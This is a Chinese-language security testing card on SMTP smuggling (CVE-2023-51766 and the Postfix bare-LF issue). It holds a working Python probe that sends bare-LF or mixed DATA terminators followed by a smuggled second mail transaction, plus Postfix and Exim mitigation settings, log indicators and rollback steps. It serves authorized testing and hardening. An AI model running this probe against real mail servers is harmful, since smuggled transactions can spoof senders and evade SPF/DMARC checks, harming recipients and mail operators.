# SMTP DATA 边界探针与 SaaS 发信防护配置（R-IA-17）

语言/运行时：Python 3.11+（本机 Python 3.14.8）；Postfix/Exim 配置文本 ｜ 平台与架构：Linux x86-64（探测脚本跨平台可移植；MTA 配置按对应发行版生效） ｜ 依赖与版本：Python 标准库 `argparse`/`json`/`socket`/`sys`；Postfix 3.8.4+ 或 3.9+、Exim 4.97 及之前配置核对（补丁版本 4.97.1/4.98+ 优先） ｜ 前提与权限：仅对自有或明确授权的隔离 SMTP 端点测试；不向真实收件人投递；MTA 配置修改需授权管理员和回滚窗口 ｜ 动作：向授权测试端点发送不同 DATA 终止符并记录响应，核对 Postfix/Exim 对裸 LF 与 CHUNKING/PIPELINING 的防护配置，说明 SaaS 发信域对齐检查 ｜ 占位符：`<SMTP_HOST>`、`<SMTP_PORT>`、`<SENDER>`、`<RECIPIENT>`、`<MODE>` ｜ 证据状态：靶场实测

## 用途与边界

本卡对应 R-IA-17。`smtp_boundary_probe.py` 面向授权隔离 SMTP 测试端点，向目标发送一轮 SMTP 会话，在 `DATA` 阶段使用指定的边界序列（标准 CRLF.CRLF、裸 LF.LF 或混合 CRLF.LF），并在非标准模式后追加第二封事务命令，记录服务端每阶段回复。它只用于观察不同前端/后端对 DATA 结束符的解析差异，不能替代对真实 Postfix/Exim 版本的漏洞验证，也不能用于向未授权邮件服务器或真实收件人发送邮件。

本地合成端点实测显示：宽松接收端会把裸 `\n.\n` 之后的第二组 `MAIL FROM/RCPT TO/DATA` 当作新事务并返回成功队列响应；只认 `\r\n.\r\n` 的严格接收端在收到同样输入后继续等待终止符，没有按第二事务返回 `250`。这只证明两端存在 DATA 定界解析差异；OpenSMTP/Postfix/Exim 的真实行为取决于版本与配置，需要结合官方修复和本卡配置核对。

SaaS 发信场景的常见风险是：组织授权第三方发信平台代发，但 SPF 未包含其退信域或 include 链过深、DKIM 的 `d=`/`s=` 未与组织 `From` 域对齐、DMARC 停留在 `p=none` 只监控不拦截，或允许过宽的通配策略。本卡不包含真实厂商域名；具体 DNS 查询与对齐判断见 [邮件认证检查.md](../命令卡/初始访问命令卡/邮件认证检查.md) 和 [邮件认证绕过分析.md](../命令卡/初始访问命令卡/邮件认证绕过分析.md)。

## 源码段

### 1. 终止符表、参数与响应读取

这一段定义三种 DATA 终止符、参数解析和单条 SMTP 回复读取。`read_response` 按 SMTP 多行回复规则等待最后一行第 4 个字符为空格，遇到超时或对端关闭也会返回已读到内容，避免探针卡死。

```python
# smtp_boundary_probe.py 第 1/2 段：终止符表、参数与响应读取
"""Authorized SMTP DATA boundary probe.

Sends one crafted DATA terminator and optionally a second transaction, then records
server responses. Exit 1 on invalid arguments, 2 on network or protocol error, 0 on run.
"""

import argparse
import json
import socket
import sys

# 只在授权隔离端点使用这些边界序列；不要向真实用户收件地址发送测试邮件。
TERMINATORS = {
    "crlf": b"\r\n.\r\n",
    "bare-lf": b"\n.\n",
    "mixed": b"\r\n.\n",
}


def build_parser():
    """Define target endpoint, envelope values, terminator mode and timeout."""
    p = argparse.ArgumentParser(description="Authorized SMTP DATA boundary probe")
    # 主机、端口和信封地址均由调用方显式提供，代码不写死真实地址或收件人。
    p.add_argument("--host", default="", help="Authorized lab SMTP host")
    p.add_argument("--port", type=int, default=None, help="Authorized lab SMTP port")
    p.add_argument("--sender", default="", help="Envelope and header sender")
    p.add_argument("--recipient", default="", help="Envelope recipient")
    p.add_argument("--mode", choices=sorted(TERMINATORS), default="bare-lf",
                   help="DATA terminator style to test")
    p.add_argument("--timeout", type=float, default=2.0, help="Socket timeout in seconds")
    return p


def read_response(sock):
    """Read one SMTP reply, including multiline replies, with a short timeout."""
    chunks = []
    # SMTP 多行回复以 "250-" 续行，最后一行是 "250 "；读到第 4 字节为空格即结束。
    while True:
        try:
            data = sock.recv(4096)
        except socket.timeout:
            break
        if not data:
            break
        chunks.append(data)
        joined = b"".join(chunks)
        lines = joined.splitlines()
        # 限制单次读取上限，避免异常服务端无限发送导致探针内存增长。
        if lines and len(lines[-1]) >= 4 and lines[-1][3:4] == b" ":
            break
        if len(joined) > 65536:
            break
    return b"".join(chunks).decode("utf-8", "replace")
```

条件：仅在自有或明确授权的隔离 SMTP 端点运行；`<SMTP_HOST>`、`<SMTP_PORT>`、`<SENDER>`、`<RECIPIENT>` 必须指向测试环境；`<MODE>` 选择 `crlf`、`bare-lf` 或 `mixed`。
检测/噪声：脚本只连接一个指定 TCP 端点并发送有限 SMTP 命令和 DATA 内容；测试端点日志会出现一次 SMTP 会话，非 `crlf` 模式可能留下不符合规范的终止符和额外事务命令，不会自动重试或扫描其他端口。

### 2. 报文构造、探针会话与入口

这一段构造一封最小测试邮件和可选的第二事务，在建立连接后逐条发送 `EHLO`、`MAIL FROM`、`RCPT TO`、`DATA` 和测试载荷，最后以 JSON 汇总各阶段响应。错误码与 `E_ARG`/`E_NET` 帮助脚本化区分参数问题和网络问题。

```python
# smtp_boundary_probe.py 第 2/2 段：报文构造、探针会话与入口
def build_message(args):
    """Build a minimal message and a second transaction using the requested terminator."""
    msg = (
        f"From: {args.sender}\r\n"
        f"To: {args.recipient}\r\n"
        "Subject: SMTP DATA boundary probe\r\n"
        "\r\n"
        "first body line\r\n"
    ).encode("ascii", "strict")
    terminator = TERMINATORS[args.mode]
    # 标准模式只发送一封邮件并以 QUIT 结束；其他模式在终止符后拼接第二事务。
    if args.mode == "crlf":
        return msg + terminator + b"QUIT\r\n"
    smuggled = (
        f"MAIL FROM:<{args.sender}>\r\n"
        f"RCPT TO:<{args.recipient}>\r\n"
        "DATA\r\n"
        "Subject: second transaction\r\n"
        "\r\n"
        "second body\r\n"
        ".\r\n"
        "QUIT\r\n"
    ).encode("ascii", "strict")
    return msg + terminator + smuggled


def run_probe(args):
    """Connect to the lab SMTP endpoint, exchange commands, and collect replies."""
    payload = build_message(args)
    transcript = []
    # 使用带超时的短连接，避免端点不响应时长期占用套接字。
    with socket.create_connection((args.host, args.port), timeout=args.timeout) as sock:
        sock.settimeout(args.timeout)
        transcript.append(("greeting", read_response(sock)))
        # EHLO 使用本机主机名而不是写死域名，便于在隔离环境中复现。
        ehlo_name = socket.gethostname() or "mail-client"
        commands = [
            f"EHLO {ehlo_name}\r\n".encode("ascii", "ignore"),
            f"MAIL FROM:<{args.sender}>\r\n".encode("ascii"),
            f"RCPT TO:<{args.recipient}>\r\n".encode("ascii"),
            b"DATA\r\n",
        ]
        for command in commands:
            sock.sendall(command)
            transcript.append((command.decode("ascii", "replace").strip() or "DATA",
                               read_response(sock)))
        sock.sendall(payload)
        # 收集载荷发送后的响应，最多 8 次；收到 221 或连接关闭即停止。
        replies = []
        for _ in range(8):
            reply = read_response(sock)
            if not reply:
                break
            replies.append(reply)
            if reply.startswith("221"):
                break
        transcript.append(("payload", "".join(replies)))
    result = {
        "mode": args.mode,
        "bytes_sent": len(payload),
        "terminator_hex": TERMINATORS[args.mode].hex(),
        "responses": [{"stage": stage, "reply": reply} for stage, reply in transcript],
    }
    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0


def validate_args(args):
    """Validate endpoint and envelope arguments before opening a socket."""
    if not args.host or args.port is None or not (1 <= args.port <= 65535):
        print("E_ARG: --host and --port 1..65535 are required", file=sys.stderr)
        return False
    if not args.sender or not args.recipient:
        print("E_ARG: --sender and --recipient are required", file=sys.stderr)
        return False
    if args.timeout <= 0:
        print("E_ARG: --timeout must be > 0", file=sys.stderr)
        return False
    return True


def main():
    """Validate arguments, execute one probe, and map failures to exit codes."""
    args = build_parser().parse_args()
    if not validate_args(args):
        return 1
    try:
        return run_probe(args)
    except (OSError, UnicodeError) as exc:
        print(f"E_NET: {exc}", file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
```

条件：端点必须是本地隔离模拟 SMTP 服务或明确授权的测试服务器；`<SENDER>` 与 `<RECIPIENT>` 使用测试域和测试信箱；不得用于真实企业收件人或第三方服务。
检测/噪声：端点日志可能出现一次异常 DATA 终止符、额外 `MAIL FROM`/`RCPT TO` 事务或协议解析错误；宽松服务端可能返回第二次 `250`，严格服务端可能超时且无响应。脚本自身只输出 JSON，不保存邮件正文。

### 3. Postfix 裸换行与未认证流水线防护

Postfix 官方在 3.8.4 等旧稳定版引入 `smtpd_forbid_bare_newline`，3.9 起默认 `normalize`，并要求传播 CRLF.CRLF 标准终止序列。本段配置要求 DATA 使用标准终止序列，把裸 LF 按 CRLF 规范化处理，同时排除本机网络，并启用未认证流水线防护；旧补丁版只支持 `yes` 时把值改为 `yes` 或优先升级。

```ini
# postfix-main.cf 第 1/1 段：禁止裸换行与未认证流水线（Postfix 3.9+ 或已回填补丁）
smtpd_forbid_bare_newline = normalize
smtpd_forbid_bare_newline_exclusions = $mynetworks
smtpd_forbid_unauth_pipelining = yes
```

条件：需要按实际 `postfix` 版本核对参数：3.9+ 默认可使用 `normalize`；3.8.5/3.7.10/3.6.14/3.5.24+ 可显式设置 `normalize`；3.8.4/3.7.9/3.6.13/3.5.23 使用 `yes`；更早版本无此参数，应优先升级。修改前备份 `main.cf`，修改后执行 `postfix check`、`postconf -n` 并重新加载。
检测/噪声：配置生效后，带裸 LF 的非标准客户端可能被规范化或被拒绝；若设为 `reject` 会出现含 `bare LF received` 的日志并可能拒绝合法 web 应用或负载均衡健康检查。`smtpd_forbid_unauth_pipelining = yes` 会断开违反流水线约束的未认证客户端，可能增加合法运维脚本的失败噪声。

### 4. Exim 关闭 CHUNKING 与保持同步校验

Exim 4.97.1 之前，在同时对外宣告 PIPELINING 与 CHUNKING 且 DATA 使用异常终止序列时可能发生第二封事务注入（CVE-2023-51766）。优先升级到 4.97.1/4.98 或更高版本；无法立即升级时可关闭 CHUNKING 通告，使 DATA 命令的异常同步触发检查。`smtp_enforce_sync` 默认 true，部分面板托管环境可能改为 false，应核对实际配置。

```ini
# exim.conf 第 1/1 段：关闭 CHUNKING 通告并保持同步校验（CVE-2023-51766 缓解）
smtp_enforce_sync = true
chunking_advertise_hosts =
```

条件：适用于仍需缓解旧版 Exim 的场景；修改需在授权维护窗口进行，先确认 `exim -bV` 版本与当前 `chunking_advertise_hosts`/`smtp_enforce_sync` 设置，备份配置后再应用。若业务依赖 CHUNKING，应改为关闭 PIPELINING 通告或直接升级到修复版本。
检测/噪声：客户端若依赖 CHUNKING 会退回 DATA/BDAT 以外的兼容路径或连接失败；错误的流水线命令会触发 `554 SMTP synchronization error` 并断开连接。配置修改本身会改变 SMTP 能力协商结果，需先在测试域观察日志。

## 校验与运行

校验：`python3 -m py_compile smtp_boundary_probe.py`；本机语法编译通过，并对本地隔离宽松/严格 SMTP 接收端完成实测。
`python3 smtp_boundary_probe.py --host <SMTP_HOST> --port <SMTP_PORT> --sender <SENDER> --recipient <RECIPIENT> --mode <MODE>`
条件：仅对自有或明确授权的隔离 SMTP 端点执行；先用 `--mode crlf` 验证正常会话，再按授权范围测试 `--mode bare-lf` 或 `mixed`；不要指向真实用户邮箱。
作用：输出包含 `mode`、`bytes_sent`、`terminator_hex` 和 `responses` 的 JSON；本地宽松接收端在 `bare-lf` 下把第二事务当作新邮件返回队列成功，严格接收端只认 CRLF.CRLF 并保持等待。返回码 0 表示探针执行完成，1 为参数错误 `E_ARG`，2 为网络/编码错误 `E_NET`。
校验：`postconf -n`（Postfix）或 `exim -bV`（Exim）可在部署前核对版本与配置项；本机未安装 Postfix，相关配置与日志字段按 Postfix/Exim 官方文档核对。
条件：配置修改后、重载服务前使用；Postfix 亦可执行 `postfix check` 验证语法。若命令不存在或服务未运行，只能说明当前主机没有对应组件，不能据此判断配置有效。
作用：确认目标 MTA 版本支持和实际参数值；旧版没有 `smtpd_forbid_bare_newline` 时应在报告中标记为待升级，而不是认为已配置防护。

## 预期行为与失败分支

- 本机实测覆盖：`smtp_boundary_probe.py` 的语法编译、参数校验、对宽松/严格本地 SMTP 接收端的 `bare-lf` 探针、响应 JSON 输出，以及严格接收端无 `250` 响应分支；Postfix/Exim 配置、日志文字与版本矩阵按官方文档核对，未在生产或真实邮件网关执行修改。
- 若 `<SMTP_HOST>`/`<SMTP_PORT>` 不可达或超时，返回 2 并打印 `E_NET`；若缺少信封地址或端口越界，返回 1 并打印 `E_ARG`。`--mode crlf` 仅用于正常对照，不能用来证明端点不存在解析差异。
- 严格接收端等待 `\r\n.\r\n` 时可能读完整个超时窗口仍没有最终响应，输出里的 `responses` 中 `payload` 为空是预期现象；不要把这个现象单独解释为可利用漏洞。
- MTA 版本不匹配配置会产生启动或重载错误：Postfix 旧版可能报未知参数，Exim 旧版可能没有 `chunking_advertise_hosts` 或在修复版已改用严格 CRLF 校验；遇到这种情况应回退配置并升级。
- SaaS 发信域未在 SPF 中包含代发主机、DKIM 签名域与 `From` 不对齐或 DMARC 仍为 `p=none` 时，认证结果可能只是监控而非拦截；此类问题需结合 DNS 记录和邮件头核验，不可仅凭一封邮件下结论。

## 对应检测观测

- SMTP 网关和 MTA 日志：`bare LF received`、`notes=bare_lf`（Postfix 特定版本/配置）、`554 SMTP synchronization error`（Exim）、DATA 阶段异常断开、同一连接出现两个 `MAIL FROM`/`RCPT TO` 事务或 `DATA` 后紧跟可疑命令。
- 网络侧：同一源在短时间内多次建立 SMTP 会话、DATA 内容以 `\n.\n` 或 `\r\n.\n` 结束、连接中夹杂未完成事务；应结合授权测试窗口和源地址判断，避免把测试探针误报为攻击。
- SaaS 发信侧：邮件网关认证结果出现 `spf=none/softfail`、`dkim=none/fail`、`dmarc=none/fail` 或 `From` 与信封域不对齐，DMARC 聚合报告可用于回溯代发源；配置变更在 MTA 日志中会体现为能力通告和连接中断变化。

## 清理与回滚

- 停止本地 SMTP 测试接收端，删除测试期间生成的输出与临时日志；确认没有残留的 `smtp_boundary_probe.py` 进程。
- Postfix/Exim 配置修改前保留原始配置备份；测试完成后恢复备份，执行 `postfix check`/`postfix reload` 或相应的 Exim 配置校验与重载，并观察 SMTP 能力协商与日志是否恢复正常。
- 清理测试邮件队列中由本地探针生成的事务（如有），不要向真实收件人发送清理邮件；若在隔离环境测试，关闭网络命名空间或虚拟网卡即可回收环境。

## 来源与许可

- 项目自行补写，MIT 许可；本机在 Kali GNU/Linux Rolling（WSL2）隔离环境用 Python 3.14.8 对本地合成 SMTP 接收端验证探针脚本；Postfix/Exim 防护配置与版本差异参考官方公告和文档核对，未修改真实 MTA。
- Postfix SMTP smuggling 说明与 `postconf` 参数参考 `http://www.postfix.org/smtp-smuggling.html` 与 `postconf.5.html`；版本矩阵参考 Postfix 3.8.5/3.9 发布公告。Exim CVE-2023-51766 参考 `https://github.com/Exim/exim/blob/master/doc/doc-txt/cve-2023-51766` 及 Exim 配置文档；升级版本以 4.97.1/4.98+ 优先。
- 卡片不包含真实邮件域名、真实 SMTP 地址、真实凭据或第三方 SaaS 密钥；测试数据全部使用占位符。
